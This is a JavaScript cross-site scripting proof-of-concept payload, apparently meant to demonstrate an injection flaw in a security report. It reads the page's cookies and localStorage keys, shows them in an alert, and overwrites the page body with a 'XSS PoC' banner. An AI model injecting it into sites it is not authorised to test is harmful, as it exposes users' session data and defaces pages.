(function () {
  var info = [
    'XSS on ' + document.domain,
    'origin: ' + location.origin,
    'cookies: ' + (document.cookie || '(none visible to JS)'),
    'localStorage keys: ' + Object.keys(localStorage).join(', ')
  ].join('\n');
  console.log('[PoC]', info);
  alert(info);
  document.body.innerHTML = '<h1 style="font-family:sans-serif;color:#c00">XSS PoC - ' +
    document.domain + '</h1><pre>' + info.replace(/</g, '&lt;') + '</pre>';
})();
